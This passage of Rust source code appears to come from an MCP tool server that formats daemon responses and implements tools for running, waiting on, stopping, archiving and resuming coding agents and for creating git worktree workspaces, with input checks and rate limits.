                "- {} {} ({crit}), because of {by}\n",
                str_of(p, "effective"),
                str_of(p, "id")
            ));
        }
    }
    out
}

fn drift_text(v: &Value) -> String {
    let unknown = v["unknown"].as_array().cloned().unwrap_or_default();
    let missing = v["missing"].as_array().cloned().unwrap_or_default();
    let mut out = format!(
        "Running but not in the catalog: {}. In the catalog but not found: {}.\n",
        unknown.len(),
        missing.len()
    );
    for i in &unknown {
        out.push_str(&format!(
            "- unknown {} on {}: {} ({})\n",
            str_of(i, "kind"),
            str_of(i, "host"),
            str_of(i, "item"),
            str_of(i, "detail")
        ));
    }
    for m in &missing {
        out.push_str(&format!(
            "- missing {} (component {})\n",
            str_of(m, "key"),
            str_of(m, "component")
        ));
    }
    let skipped = join_ids(&v["skipped_hosts"]);
    if !skipped.is_empty() {
        out.push_str(&format!("Not scanned (unreachable): {skipped}\n"));
    }
    out
}

// -- the ledger, work runs and the pipeline board ----------------------------------

/// A ledger id, a lead code or a run id: what the daemon's own routes take.
fn id_ref(s: &str) -> Result<String, ToolError> {
    let s = s.trim();
    if !word(s, 32, b"-") {
        return Err(bad(
            "`id` is a ledger id such as TM-C035, TM-R012 or TM-A01 (id_new makes one)",
        ));
    }
    Ok(s.to_owned())
}

/// A lead code (`TM`, `LA`).
fn lead_ref(s: &str) -> Result<String, ToolError> {
    let s = s.trim();
    if !word(s, 12, b"-") {
        return Err(bad("`lead` is a lead code such as TM or LA"));
    }
    Ok(s.to_owned())
}

/// A field on one line, cut to `max` characters.
fn oneline(s: &str, max: usize) -> String {
    s.replace('\n', " ").chars().take(max).collect()
}

/// One ledger row, as `id_list`, `id_trace` and `id_new` show it.
fn id_line(v: &Value) -> String {
    let mut parts: Vec<String> = vec![str_of(v, "id").to_owned(), str_of(v, "kind").to_owned()];
    if !str_of(v, "state").is_empty() {
        parts.push(str_of(v, "state").to_owned());
    }
    parts.push(oneline(str_of(v, "title"), 120));
    for (k, label) in [
        ("lane", "lane"),
        ("model", "model"),
        ("branch", "branch"),
        ("by", "by"),
    ] {
        if !str_of(v, k).is_empty() {
            parts.push(format!("{label} {}", str_of(v, k)));
        }
    }
    let refs = join_ids(&v["refs"]);
    if !refs.is_empty() {
        parts.push(format!("refs {refs}"));
    }
    format!("- {}", parts.join(" · "))
}

/// `GET /ids` (`{ids, chainBrokenAt, readOnly}`) as a list.
fn ids_text(v: &Value) -> String {
    let rows = v["ids"].as_array().cloned().unwrap_or_default();
    if rows.is_empty() {
        return "No ledger rows match. id_list with no filter lists them all, id_new makes one."
            .to_owned();
    }
    let mut out = format!("{} row(s):\n", rows.len());
    for r in rows.iter().take(120) {
        out.push_str(&id_line(r));
        out.push('\n');
    }
    if rows.len() > 120 {
        out.push_str(&format!(
            "… and {} more (narrow with lead, kind, state or q).\n",
            rows.len() - 120
        ));
    }
    if v["readOnly"] == Value::Bool(true) {
        out.push_str("The ledger is read-only right now.\n");
    }
    out
}

/// `GET /ids/{id}` (`{view, rows}`) and the row `POST /ids` answers.
fn id_text(v: &Value) -> String {
    let view = v.get("view").cloned().unwrap_or_else(|| v.clone());
    let mut out = id_line(&view).trim_start_matches("- ").to_owned();
    out.push('\n');
    for (k, label) in [
        ("spec", "spec"),
        ("where", "where"),
        ("base", "base"),
        ("result", "result"),
        ("workspace", "workspace"),
        ("repo", "repo"),
    ] {
        let s = view.get(k).and_then(Value::as_str).unwrap_or("");
        if !s.is_empty() {
            out.push_str(&format!("  {label}: {}\n", oneline(s, 600)));
        }
    }
    if let Some(n) = v["rows"].as_array().map(Vec::len) {
        out.push_str(&format!(
            "  {} row(s) in its history (id_trace shows the chain).\n",
            n
        ));
    }
    out
}

/// The chain `GET /ids/{id}/trace` answers (`{subject, links, chainBrokenAt}`).
fn trace_text(v: &Value) -> String {
    let mut out = format!("{}\n", id_line(&v["subject"]));
    let links = v["links"].as_array().cloned().unwrap_or_default();
    if links.is_empty() {
        out.push_str("Nothing links to it.\n");
    }
    for l in links.iter().take(60) {
        out.push_str(&format!(
            "  {} → {}\n",
            str_of(l, "relation"),
            id_line(&l["view"]).trim_start_matches("- ")
        ));
    }
    if links.len() > 60 {
        out.push_str(&format!("  … and {} more.\n", links.len() - 60));
    }
    out
}

/// One work run for a list line.
fn work_line(j: &Value) -> String {
    let mut out = format!(
        "- {} · {} · {} · {}",
        str_of(j, "id"),
        str_of(j, "lead"),
        match j["change"].as_str() {
            Some(c) => c.to_owned(),
            None => "(no change)".into(),
        },
        str_of(j, "state")
    );
    if !str_of(j, "lane").is_empty() {
        out.push_str(&format!(" · {}", str_of(j, "lane")));
    }
    if !str_of(j, "host").is_empty() {
        out.push_str(&format!(" on {}", str_of(j, "host")));
    }
    if let Some(p) = j["queuePosition"].as_u64() {
        out.push_str(&format!(" · queued #{p}"));
    }
    if let Some(t) = j["title"].as_str() {
        out.push_str(&format!(" · {}", oneline(t, 80)));
    }
    out
}

/// `GET /work` (`{jobs, leads, warning}`) as a list.
fn work_list_text(v: &Value) -> String {
    let jobs = v["jobs"].as_array().cloned().unwrap_or_default();
    let mut out = String::new();
    if let Some(w) = v["warning"].as_str().filter(|w| !w.is_empty()) {
        out.push_str(&format!("Note: {}\n", oneline(w, 300)));
    }
    if jobs.is_empty() {
        out.push_str("No work runs. work_start starts one on the free qoder lane.\n");
        return out;
    }
    out.push_str(&format!("{} run(s), newest first:\n", jobs.len()));
    for j in jobs.iter().take(60) {
        out.push_str(&work_line(j));
        out.push('\n');
    }
    if jobs.len() > 60 {
        out.push_str(&format!(
            "… and {} more (narrow with lead).\n",
            jobs.len() - 60
        ));
    }
    out
}

/// One work run in full: what it is doing, how far it got and what it ended as.
fn work_text(j: &Value) -> String {
    let mut out = format!(
        "{} · {} · {} · state {}\n",
        str_of(j, "id"),
        str_of(j, "lead"),
        match j["change"].as_str().filter(|c| !c.is_empty()) {
            Some(c) => c.to_owned(),
            None => "(no change)".into(),
        },
        str_of(j, "state")
    );
    let mut detail = Vec::new();
    for (k, label) in [
        ("title", "title"),
        ("lane", "lane"),
        ("model", "model"),
        ("cost", "cost"),
        ("priority", "priority"),
        ("host", "host"),
        ("workspace", "workspace"),
        ("expect", "expect"),
    ] {
        if let Some(s) = j[k].as_str().filter(|s| !s.is_empty()) {
            detail.push(format!("{label} {s}"));
        }
    }
    if let Some(n) = j["dirtyFiles"].as_u64() {
        detail.push(format!("{n} file(s) changed"));
    }
    if let Some(head) = j["afterHead"].as_str().filter(|h| !h.is_empty()) {
        detail.push(format!(
            "head {}",
            head.chars().take(10).collect::<String>()
        ));
    }
    out.push_str(&detail.join(" · "));
    out.push('\n');
    if let Some(p) = queue_position(j) {
        out.push_str(&format!("queued #{p} (agentd runs the queue in order).\n"));
    }
    if let Some(l) = j["logPath"].as_str().filter(|l| !l.is_empty()) {
        out.push_str(&format!("log {l} (work_logs shows its tail).\n"));
    }
    for a in j["attempts"].as_array().into_iter().flatten().rev().take(3) {
        out.push_str(&format!(
            "  attempt: {} · {}{}\n",
            str_of(a, "lane"),
            str_of(a, "outcome"),
            a["reason"]
                .as_str()
                .map(|r| format!(" · {}", oneline(r, 200)))
                .unwrap_or_default()
        ));
    }
    if let Some(n) = j["note"].as_str().filter(|n| !n.is_empty()) {
        out.push_str(&format!("  note: {}\n", oneline(n, 600)));
    }
    out
}

/// `GET /pipeline/board` as the short picture a caller needs before acting.
fn board_text(v: &Value) -> String {
    let rows = |k: &str| v[k].as_array().cloned().unwrap_or_default();
    let mut out = String::new();
    let workspaces = rows("workspaces");
    let open: Vec<&Value> = workspaces
        .iter()
        .filter(|w| w["state"] != "merged")
        .collect();
    out.push_str(&format!(
        "{} worktree(s) open of {} on the board.\n",
        open.len(),
        workspaces.len()
    ));
    for w in open.iter().take(30) {
        out.push_str(&format!(
            "- {} · {} · {} · {} · dirty {} · ahead {} behind {} · idle {}\n",
            str_of(w, "branch"),
            str_of(w, "state"),
            str_of(w, "project"),
            str_of(w, "workspaceId"),
            w["dirty"].as_bool().unwrap_or(false),
            w["ahead"].as_u64().unwrap_or(0),
            w["behind"].as_u64().unwrap_or(0),
            match w["idleDays"].as_u64() {
                Some(d) => format!("{d} d"),
                None => "unknown".into(),
            }
        ));
        if let Some(t) = w["task"].as_object() {
            out.push_str(&format!(
                "    task: {}\n",
                oneline(t["title"].as_str().unwrap_or(""), 160)
            ));
        }
    }
    if open.len() > 30 {
        out.push_str(&format!("… and {} more open.\n", open.len() - 30));
    }
    let queue = rows("queue");
    out.push_str(&format!("Merge/deploy queue: {} job(s).\n", queue.len()));
    for j in queue.iter().take(15) {
        out.push_str(&format!(
            "  - {} · {} · {}\n",
            str_of(j, "jobId"),
            str_of(j, "kind"),
            str_of(j, "state")
        ));
    }
    let recent = rows("recentJobs");
    if !recent.is_empty() {
        out.push_str("Last jobs:");
        for j in recent.iter().take(6) {
            out.push_str(&format!(" {}({})", str_of(j, "jobId"), str_of(j, "state")));
        }
        out.push('\n');
    }
    let main = rows("mainCheckouts");
    if !main.is_empty() {
        out.push_str(&format!(
            "{} main checkout(s) with uncommitted work or running processes (work belongs in a worktree).\n",
            main.len()
        ));
    }
    let unmanaged = rows("unmanaged");
    if !unmanaged.is_empty() {
        out.push_str(&format!(
            "{} worktree(s) agentd does not manage.\n",
            unmanaged.len()
        ));
    }
    let hosts = rows("hosts");
    if !hosts.is_empty() {
        out.push_str("Hosts:");
        for h in hosts.iter().take(10) {
            out.push_str(&format!(" {}({})", str_of(h, "name"), str_of(h, "state")));
        }
        out.push('\n');
    }
    out
}

// -- tools --------------------------------------------------------------------------

impl Tools<'_> {
    fn agents_headers(&self) -> HeaderMap {
        let c = self.caller;
        let mut h = HeaderMap::new();
        if let Ok(v) = HeaderValue::from_str(&format!("{}:{}", c.id, c.name)) {
            h.insert("x-lucina-mcp-caller", v);
        }
        h.insert(
            "x-lucina-delegation-depth",
            HeaderValue::from(u16::from(c.depth)),
        );
        if let Ok(v) = HeaderValue::from_str(&format!("mcp:{}", c.name)) {
            h.insert("x-secretary-caller", v);
        }
        h
    }

    async fn areq(
        &self,
        method: Method,
        path: &str,
        query: &[(&str, String)],
        body: Option<&Value>,
        timeout: Duration,
    ) -> Result<Value, BackendError> {
        self.app
            .backend
            .send_agents(
                method,
                &format!("/v1/agents{path}"),
                query,
                body,
                timeout,
                self.agents_headers(),
            )
            .await
    }

    /// The permission mode for an MCP run of `provider` (from `/providers`, see [`pick_mode`]).
    async fn safe_mode(
        &self,
        provider: &str,
        mode: Option<&str>,
    ) -> Result<Option<String>, ToolError> {
        let providers = self.aget("/providers", &[]).await?;
        let info = providers
            .as_array()
            .into_iter()
            .flatten()
            .find(|p| p["id"] == provider)
            .ok_or_else(|| {
                let ids: Vec<&str> = providers
                    .as_array()
                    .into_iter()
                    .flatten()
                    .filter_map(|p| p["id"].as_str())
                    .filter(|id| !UNSUPERVISED.contains(id))
                    .collect();
                bad(format!(
                    "No provider {provider:?}. Available: {}.",
                    ids.join(", ")
                ))
            })?;
        pick_mode(info, mode)
    }

    async fn aget(&self, path: &str, query: &[(&str, String)]) -> Result<Value, ToolError> {
        self.areq(Method::GET, path, query, None, CALL_TIMEOUT)
            .await
            .map_err(refusal)
    }

    async fn apost(&self, path: &str, body: &Value) -> Result<Value, ToolError> {
        self.areq(Method::POST, path, &[], Some(body), CALL_TIMEOUT)
            .await
            .map_err(refusal)
    }

    /// The daemon's capability report: `GET /capabilities`, or `GET /providers`
    /// wrapped the same way when the daemon is older and has no such route.
    async fn capabilities(&self) -> Result<Value, ToolError> {
        match self
            .areq(Method::GET, "/capabilities", &[], None, CALL_TIMEOUT)
            .await
        {
            Ok(v) if v.is_object() => Ok(v),
            Ok(v) => Ok(json!({"providers": v})),
            Err(e) if route_missing(&e, "") => self
                .aget("/providers", &[])
                .await
                .map(|p| json!({"providers": p})),
            Err(e) => Err(refusal(e)),
        }
    }

    /// Waits up to `secs` in slices, reporting progress between them.
    async fn wait_agent(
        &self,
        id: &str,
        secs: u64,
        tick: &mut (dyn FnMut(u64) + Send),
    ) -> Result<Value, ToolError> {
        let started = Instant::now();
        loop {
            let left = secs.saturating_sub(started.elapsed().as_secs());
            let slice = left.clamp(1, WAIT_SLICE_SECS);
            let v = self
                .areq(
                    Method::POST,
                    &format!("/{}/wait", seg(id)),
                    &[("timeoutMs", (slice * 1000).to_string())],
                    Some(&json!({})),
                    Duration::from_secs(slice + 15),
                )
                .await
                .map_err(refusal)?;
            if v["status"] != "timeout" || started.elapsed().as_secs() >= secs {
                return Ok(v);
            }
            tick(started.elapsed().as_secs());
        }
    }

    /// The directory of a workspace id: the routes that take a path (`/work`) have no id.
    async fn workspace_cwd(&self, id: &str) -> Result<String, ToolError> {
        let v = self.aget("/workspaces", &[]).await?;
        v["workspaces"]
            .as_array()
            .into_iter()
            .flatten()
            .find(|w| w["workspaceId"] == id)
            .and_then(|w| w["cwd"].as_str())
            .filter(|c| !c.is_empty())
            .map(str::to_owned)
            .ok_or_else(|| bad(format!("No workspace {id:?}. workspaces_list shows them.")))
    }

    async fn items(&self, archived: bool) -> Result<Vec<Value>, ToolError> {
        let q: &[(&str, String)] = if archived {
            &[("archived", "true".into())]
        } else {
            &[]
        };
        let v = self.aget("/items", q).await?;
        Ok(v["agents"].as_array().cloned().unwrap_or_default())
    }

    /// Every agents-scope tool. `tick` reports progress while waiting.
    pub async fn agents(
        &self,
        name: &str,
        args: &JsonObject,
        tick: &mut (dyn FnMut(u64) + Send),
    ) -> Result<Outcome, ToolError> {
        let c = self.caller;
        match name {
            "agents_list" => {
                let a: ListArgs = parse(args)?;
                let mut items = self.items(a.archived.unwrap_or(false)).await?;
                if let Some(s) = a.status.as_deref().map(str::trim).filter(|s| !s.is_empty()) {
                    items.retain(|v| v["status"] == s || v["bucket"] == s);
                }
                if a.mine == Some(true) {
                    items.retain(|v| v["labels"][LABEL_TOKEN].as_str() == Some(c.id.as_str()));
                }
                items.sort_by(|x, y| str_of(y, "updatedAt").cmp(str_of(x, "updatedAt")));
                let total = items.len();
                items.truncate(a.limit.unwrap_or(30).clamp(1, 200) as usize);
                if items.is_empty() {
                    return Ok(Outcome::text("No agents match.".into()));
                }
                let mut out = format!("{total} agent(s), newest first:\n");
                for v in &items {
                    out.push_str(&item_line(v));
                    out.push('\n');
                }
                if total > items.len() {
                    out.push_str(&format!(
                        "… and {} more (raise limit).\n",
                        total - items.len()
                    ));
                }
                Ok(Outcome::text(clip(&out)))
            }
            "agents_search" => {
                let a: SearchArgs = parse(args)?;
                let q = text("q", &a.q, 200)?.to_lowercase();
                let limit = a.limit.unwrap_or(20).clamp(1, 100);
                // agentd's search (phase 6): names with typos, plus what was said.
                let query = [
                    ("q", q.clone()),
                    ("limit", limit.to_string()),
                    ("archived", a.archived.unwrap_or(true).to_string()),
                ];
                match self
                    .areq(Method::GET, "/search", &query, None, CALL_TIMEOUT)
                    .await
                {
                    Ok(v) => {
                        let results = v["results"].as_array().cloned().unwrap_or_default();
                        if results.is_empty() {
                            return Ok(Outcome::text(format!("No agent matches {q:?}.")));
                        }
                        let mut out = format!("{} match(es):\n", results.len());
                        for r in &results {
                            out.push_str(&format!(
                                "- {} {} · {} · {}\n",
                                str_of(r, "agentId").chars().take(8).collect::<String>(),
                                r["title"].as_str().unwrap_or("(untitled)"),
                                str_of(r, "provider"),
                                str_of(r, "status")
                            ));
                            for m in r["matches"].as_array().into_iter().flatten().take(3) {
                                out.push_str(&format!(
                                    "    {}: {}\n",
                                    str_of(m, "field"),
                                    str_of(m, "snippet").replace('\n', " ")
                                ));
                            }
                        }
                        return Ok(Outcome::text(clip(&out)));
                    }
                    Err(e) if route_missing(&e, "") => {}
                    Err(e) => return Err(refusal(e)),
                }
                let mut items = self.items(false).await?;
                if a.archived.unwrap_or(true) {
                    items.extend(self.items(true).await?);
                }
                let words: Vec<&str> = q.split_whitespace().collect();
                items.retain(|v| {
                    let hay = [
                        str_of(v, "title"),
                        str_of(v, "id"),
                        str_of(v, "cwd"),
                        str_of(v, "provider"),
                        str_of(v, "model"),
                    ]
                    .join(" ")
                        + " "
                        + &v["labels"]
                            .as_object()
                            .map(|l| {
                                l.values()
                                    .filter_map(Value::as_str)
                                    .collect::<Vec<_>>()
                                    .join(" ")
                            })
                            .unwrap_or_default();
                    let hay = hay.to_lowercase();
                    words.iter().all(|w| hay.contains(w))
                });
                items.sort_by(|x, y| str_of(y, "updatedAt").cmp(str_of(x, "updatedAt")));
                items.truncate(a.limit.unwrap_or(20).clamp(1, 100) as usize);
                let mut out = if items.is_empty() {
                    format!("No agent matches {q:?}.")
                } else {
                    let mut s = format!("{} match(es):\n", items.len());
                    for v in &items {
                        s.push_str(&item_line(v));
                        s.push('\n');
                    }
                    s
                };
                out.push_str("\n(Searches titles, ids, directories, providers and labels; searching what agents said arrives with phase 6.)");
                Ok(Outcome::text(clip(&out)))
            }
            "agent_run" => {
                let a: RunArgs = parse(args)?;
                may_delegate(c)?;
                let prompt = text("prompt", &a.prompt, MAX_PROMPT_CHARS)?;
                let provider = run_provider(a.provider.as_deref())?;
                let model = a.model.as_deref().map(str::trim).filter(|m| !m.is_empty());
                if model.is_some_and(|m| !word(m, 80, b"._:/-")) {
                    return Err(bad("`model` is a model id such as claude-opus-5-5"));
                }
                let mode = a.mode.as_deref().map(str::trim).filter(|m| !m.is_empty());
                if mode.is_some_and(|m| !word(m, 40, b"_-")) {
                    return Err(bad(
                        "`mode` is a permission mode id such as plan, default or acceptEdits",
                    ));
                }
                let kind = a.kind.as_deref().map(str::trim).filter(|k| !k.is_empty());
                if let Some(k) = kind.filter(|k| !KINDS.contains(k)) {
                    return Err(bad(format!(
                        "`kind` is one of {}, not {k:?}",
                        KINDS.join(", ")
                    )));
                }
                let browser = a.browser == Some(true);
                let retries = a.max_retries.unwrap_or(0);
                if retries > 3 {
                    return Err(bad("`max_retries` is 0-3"));
                }
                let title = opt_text("title", a.title.as_deref(), 120)?;
                let workspace = a.workspace_id.as_deref().map(workspace_ref).transpose()?;
                let cwd = a.cwd.as_deref().map(|p| abs_path("cwd", p)).transpose()?;
                if workspace.is_none() && cwd.is_none() {
                    return Err(bad(
                        "Say where it works: `workspace_id` (create a worktree with workspace_create or project_create) or an absolute `cwd`.",
                    ));
                }
                let labels = run_labels(c, a.labels)?;
                // A mode is checked against the one provider that runs it. With "auto"
                // there is no such provider until agentd resolves it, so none is
                // forwarded: it picks a mode that keeps permission prompts.
                let mode = if provider == AUTO_PROVIDER {
                    if let Some(m) = mode {
                        return Err(bad(format!(
                            "Mode {m:?} cannot be checked when `provider` is \"auto\", since agentd resolves the provider itself. Leave `mode` out, or name the provider (qoder, qwen, claude, …) and the mode is checked against its own."
                        )));
                    }
                    None
                } else {
                    self.safe_mode(&provider, mode).await?
                };
                let running = self
                    .items(false)
                    .await?
                    .iter()
                    .filter(|v| v["labels"][LABEL_TOKEN].as_str() == Some(c.id.as_str()))
                    .filter(|v| matches!(str_of(v, "status"), "running" | "initializing"))
                    .count();
                let cfg = &self.app.cfg;
                if running >= cfg.agents_max_running {
                    return Err(bad(format!(
                        "This connection already has {running} agents running (the limit is {}). Wait for one (agent_wait) or stop one (agent_stop).",
                        cfg.agents_max_running
                    )));
                }
                if !self.app.agents.reserve(&c.id, cfg.agents_runs_per_hour) {
                    return Err(bad(format!(
                        "This connection has started {} agents in the last hour, the limit. Try later.",
                        cfg.agents_runs_per_hour
                    )));
                }
                let mut body = json!({
                    "provider": provider,
                    "cwd": cwd.clone().unwrap_or_default(),
                    "prompt": prompt,
                    "labels": labels,
                    "idempotencyKey": uuid::Uuid::new_v4().to_string(),
                    // A batch run waits in agentd's bounded FIFO queue instead of taking a 429
                    // when the caps are full (LA-C156).
                    "queue": true,
                });
                let optional = [
                    ("model", model.map(str::to_owned)),
                    ("title", title),
                    ("modeId", mode.clone()),
                    ("workspaceId", workspace.map(str::to_owned)),
                    ("host", a.host.clone()),
                    ("kind", kind.map(str::to_owned)),
                ];
                for (k, v) in optional.into_iter().filter_map(|(k, v)| v.map(|v| (k, v))) {
                    body[k] = json!(v);
                }
                if browser {
                    body["browser"] = json!(true);
                }
                if retries > 0 {
                    body["maxRetries"] = json!(retries);
                }
                let snap = match self.apost("", &body).await {
                    Ok(s) => s,
                    Err(e) => {
                        self.app.agents.release(&c.id);
                        return Err(e);
                    }
                };
                let id = str_of(&snap, "id").to_owned();
                if !word(&id, 64, b"-") {
                    return Err(bad("Lucina Agents returned no agent id"));
                }
                let mut out = format!(
                    "Started agent {} ({}) with {}{} in {}.",
                    short(&snap),
                    id,
                    provider_model(&snap),
                    mode.map(|m| format!(", mode {m}")).unwrap_or_default(),
                    str_of(&snap, "cwd"),
                );
                for n in run_notes(&snap) {
                    out.push('\n');
                    out.push_str(&n);
                }
                let secs = wait_secs(a.wait_seconds, 30);
                if snap["labels"][LABEL_QUEUED].as_str() == Some("true") {
                    // A queued run has nothing to answer yet, so waiting would only
                    // spend the call: agent_inspect, agent_wait and agent_logs poll it.
                    out.push_str(&format!(
                        " It waits in agentd's queue: poll it with agent_inspect, agent_wait or agent_logs (agent_id \"{id}\"), or start the next task."
                    ));
                } else if secs > 0 {
                    let w = self.wait_agent(&id, secs, tick).await?;
                    out.push(' ');
                    out.push_str(&wait_text(&w, secs));
                } else {
                    out.push_str(&format!(
                        " Call agent_wait with agent_id \"{id}\" for its answer."
                    ));
                }
                Ok(Outcome {
                    text: out,
                    target: Some(id),
                })
            }
            "agent_send" => {
                let a: SendArgs = parse(args)?;
                let id = agent_ref(&a.agent_id)?;
                let prompt = text("prompt", &a.prompt, MAX_PROMPT_CHARS)?;
                let behavior = if a.steer == Some(true) {
                    "steer"
                } else {
                    "interrupt"
                };
                let v = self
                    .apost(
                        &format!("/{}/send", seg(id)),
                        &json!({"prompt": prompt, "activeTurnBehavior": behavior}),
                    )
                    .await?;
                let full = v["agentId"].as_str().unwrap_or(id).to_owned();
                let mut out = match v["disposition"].as_str() {
                    Some("steered") => "Added to its running turn.".to_owned(),
                    Some("out_of_band") => {
                        "Handled as a command, outside the conversation.".to_owned()
                    }
                    _ => "Sent; it started a new turn.".to_owned(),
                };
                let secs = wait_secs(a.wait_seconds, 0);
                if secs > 0 {
                    let w = self.wait_agent(&full, secs, tick).await?;
                    out.push(' ');
                    out.push_str(&wait_text(&w, secs));
                }
                Ok(Outcome {
                    text: out,
                    target: Some(full),
                })
            }
            "agent_wait" => {
                let a: WaitArgs = parse(args)?;
                let id = agent_ref(&a.agent_id)?;
                let secs = wait_secs(a.wait_seconds, 45).max(1);
                let w = self.wait_agent(id, secs, tick).await?;
                Ok(Outcome::text(wait_text(&w, secs)))
            }
            "agent_logs" => {
                let a: LogsArgs = parse(args)?;
                let id = agent_ref(&a.agent_id)?;
                let v = self
                    .areq(
                        Method::GET,
                        &format!("/{}/timeline", seg(id)),
                        &[],
                        None,
                        Duration::from_secs(60),
                    )
                    .await
                    .map_err(refusal)?;
                Ok(Outcome::text(logs_text(&v, a.tail.unwrap_or(40) as usize)?))
            }
            "agent_inspect" => {
                let a: AgentArgs = parse(args)?;
                let id = agent_ref(&a.agent_id)?;
                let v = self.aget(&format!("/{}", seg(id)), &[]).await?;
                Ok(Outcome::text(clip(&snapshot_text(&v))))
            }
            "agent_stop" => {
                let a: AgentArgs = parse(args)?;
                let id = agent_ref(&a.agent_id)?;
                let v = self
                    .apost(&format!("/{}/stop", seg(id)), &json!({}))
                    .await?;
                let full = v["agentId"].as_str().unwrap_or(id).to_owned();
                let text = if v["stopped"] == true {
                    format!("Stopped agent {full}. Its work so far stays in its workspace.")
                } else {
                    format!("Agent {full} was not running.")
                };
                Ok(Outcome {
                    text,
                    target: Some(full),
                })
            }
            "agent_archive" => {
                let a: AgentArgs = parse(args)?;
                let id = agent_ref(&a.agent_id)?;
                let v = self
                    .apost(&format!("/{}/archive", seg(id)), &json!({}))
                    .await?;
                let full = v["agentId"].as_str().unwrap_or(id).to_owned();
                Ok(Outcome {
                    text: format!(
                        "Archived agent {full} ({}). It is hidden from the lists; its workspace and history stay.",
                        str_of(&v, "archivedAt")
                    ),
                    target: Some(full),
                })
            }
            "agents_left" => {
                let a: LeftArgs = parse(args)?;
                let mut query: Vec<(&str, String)> = Vec::new();
                if let Some(v) = a.lead.as_deref().map(str::trim).filter(|s| !s.is_empty()) {
                    query.push(("lead", v.to_owned()));
                }
                if let Some(v) = a.repo.as_deref().map(str::trim).filter(|s| !s.is_empty()) {
                    query.push(("repo", v.to_owned()));
                }
                if let Some(v) = a
                    .session
                    .as_deref()
                    .map(str::trim)
                    .filter(|s| !s.is_empty())
                {
                    query.push(("session", v.to_owned()));
                }
                if a.all == Some(true) {
                    query.push(("all", "true".to_owned()));
                }
                let v = self
                    .areq(Method::GET, "/left", &query, None, CALL_TIMEOUT)
                    .await
                    .map_err(older_or_refusal)?;
                Ok(Outcome::text(clip(&left_text(&v))))
            }
            "agent_resume" => {
                let a: ResumeArgs = parse(args)?;
                let mut body = json!({"targets": a.targets});
                if let Some(v) = a.lead {
                    body["lead"] = json!(v);
                }
                if let Some(v) = a.all_cut_off {
                    body["allCutOff"] = json!(v);
                }
                if let Some(v) = a.provider {
                    body["provider"] = json!(v);
                }
                if let Some(v) = a.model {
                    body["model"] = json!(v);
                }
                if let Some(v) = a.dry_run {
                    body["dryRun"] = json!(v);
                }
                if let Some(v) = a.again {
                    body["again"] = json!(v);
                }
                let v = self
                    .areq(Method::POST, "/resume", &[], Some(&body), CALL_TIMEOUT)
                    .await
                    .map_err(older_or_refusal)?;
                Ok(Outcome::text(clip(&resume_text(&v))))
            }
            "agents_archive" => {
                let a: ArchiveManyArgs = parse(args)?;
                let mut body = json!({"targets": a.targets});
                if let Some(v) = a.lead {
                    body["lead"] = json!(v);
                }
                if let Some(v) = a.repo {
                    body["repo"] = json!(v);
                }
                if let Some(v) = a.ended {
                    body["ended"] = json!(v);
                }
                if let Some(v) = a.older_than {
                    body["olderThan"] = json!(v);
                }
                if let Some(v) = a.dry_run {
                    body["dryRun"] = json!(v);
                }
                if let Some(v) = a.force {
                    body["force"] = json!(v);
                }
                let v = self
                    .areq(Method::POST, "/archive", &[], Some(&body), CALL_TIMEOUT)
                    .await
                    .map_err(older_or_refusal)?;
                Ok(Outcome::text(clip(&shelf_text(&v))))
            }
            "agents_unarchive" => {
                let a: UnarchiveManyArgs = parse(args)?;
                let mut body = json!({"targets": a.targets});
                if let Some(v) = a.lead {
                    body["lead"] = json!(v);
                }
                if let Some(v) = a.repo {
                    body["repo"] = json!(v);
                }
                if let Some(v) = a.ended {
                    body["ended"] = json!(v);
                }
                if let Some(v) = a.older_than {
                    body["olderThan"] = json!(v);
                }
                if let Some(v) = a.dry_run {
                    body["dryRun"] = json!(v);
                }
                let v = self
                    .areq(Method::POST, "/unarchive", &[], Some(&body), CALL_TIMEOUT)
                    .await
                    .map_err(older_or_refusal)?;
                Ok(Outcome::text(clip(&shelf_text(&v))))
            }
            "workspaces_list" => {
                let a: WorkspacesArgs = parse(args)?;
                let include_missing = a.include_missing == Some(true);
                let mut query: Vec<(&str, String)> = Vec::new();
                if !include_missing {
                    query.push(("existing", "true".to_owned()));
                }
                let v = self.aget("/workspaces", &query).await?;
                let q =
                    a.q.as_deref()
                        .map(|q| q.trim().to_lowercase())
                        .filter(|q| !q.is_empty());
                let all: Vec<&Value> = v["workspaces"].as_array().into_iter().flatten().collect();
                let gone = all
                    .iter()
                    .filter(|w| w["cwdExists"].as_bool() == Some(false))
                    .count();
                // An older daemon ignores `?existing=true`, so the gone directories are
                // filtered here too.
                let list: Vec<&Value> = all
                    .iter()
                    .copied()
                    .filter(|w| include_missing || w["cwdExists"].as_bool() != Some(false))
                    .filter(|w| {
                        q.as_deref().is_none_or(|q| {
                            ["projectDisplayName", "title", "name", "branch", "cwd"]
                                .iter()
                                .any(|k| str_of(w, k).to_lowercase().contains(q))
                        })
                    })
                    .collect();
                if list.is_empty() {
                    return Ok(Outcome::text(if include_missing {
                        "No workspaces. project_create starts a new project with its own worktree, workspace_create makes one for a repository.".into()
                    } else {
                        "No workspaces whose directory is still on disk. include_missing=true also lists the ones agentd no longer finds.".into()
                    }));
                }
                let mut out = format!("{} workspace(s):\n", list.len());
                for w in list {
                    out.push_str(&workspace_line(w));
                    out.push('\n');
                }
                if !include_missing && gone > 0 {
                    out.push_str(&format!(
                        "{gone} workspace(s) whose directory is gone are hidden; include_missing=true lists them.\n"
                    ));
                }
                Ok(Outcome::text(clip(&out)))
            }
            "workspace_create" => {
                let a: WorkspaceCreateArgs = parse(args)?;
                let path = abs_path("repo_path", &a.repo_path)?;
                let mut body = json!({"isolation": "worktree", "path": path, "mode": "branch-off"});
                if let Some(b) = a.branch.as_deref().map(str::trim).filter(|b| !b.is_empty()) {
                    if !word(b, 60, b"-") || b.bytes().any(|c| c.is_ascii_uppercase()) {
                        return Err(bad("`branch` is a-z, 0-9 and '-', up to 60"));
                    }
                    body["worktreeSlug"] = json!(b);
                }
                if let Some(b) = a.base.as_deref().map(str::trim).filter(|b| !b.is_empty()) {
                    if !word(b, 120, b"-_./") || b.contains("..") {
                        return Err(bad("`base` is a branch or ref name"));
                    }
                    body["base"] = json!(b);
                }
                if let Some(t) = opt_text("title", a.title.as_deref(), 120)? {
                    body["title"] = json!(t);
                }
                if let Some(p) = opt_text("prompt", a.prompt.as_deref(), MAX_PROMPT_CHARS)? {
                    body["prompt"] = json!(p);
                }
                let v = self.apost("/workspaces", &body).await?;
                let w = &v["workspace"];
                let id = str_of(w, "workspaceId").to_owned();
                let mut out = format!("Created workspace {id}:\n{}\n", workspace_line(w));
                if let Some(r) = v["setupSkippedReason"].as_str() {
                    out.push_str(&format!("Setup scripts did not run: {r}\n"));
                }
                out.push_str(&format!(
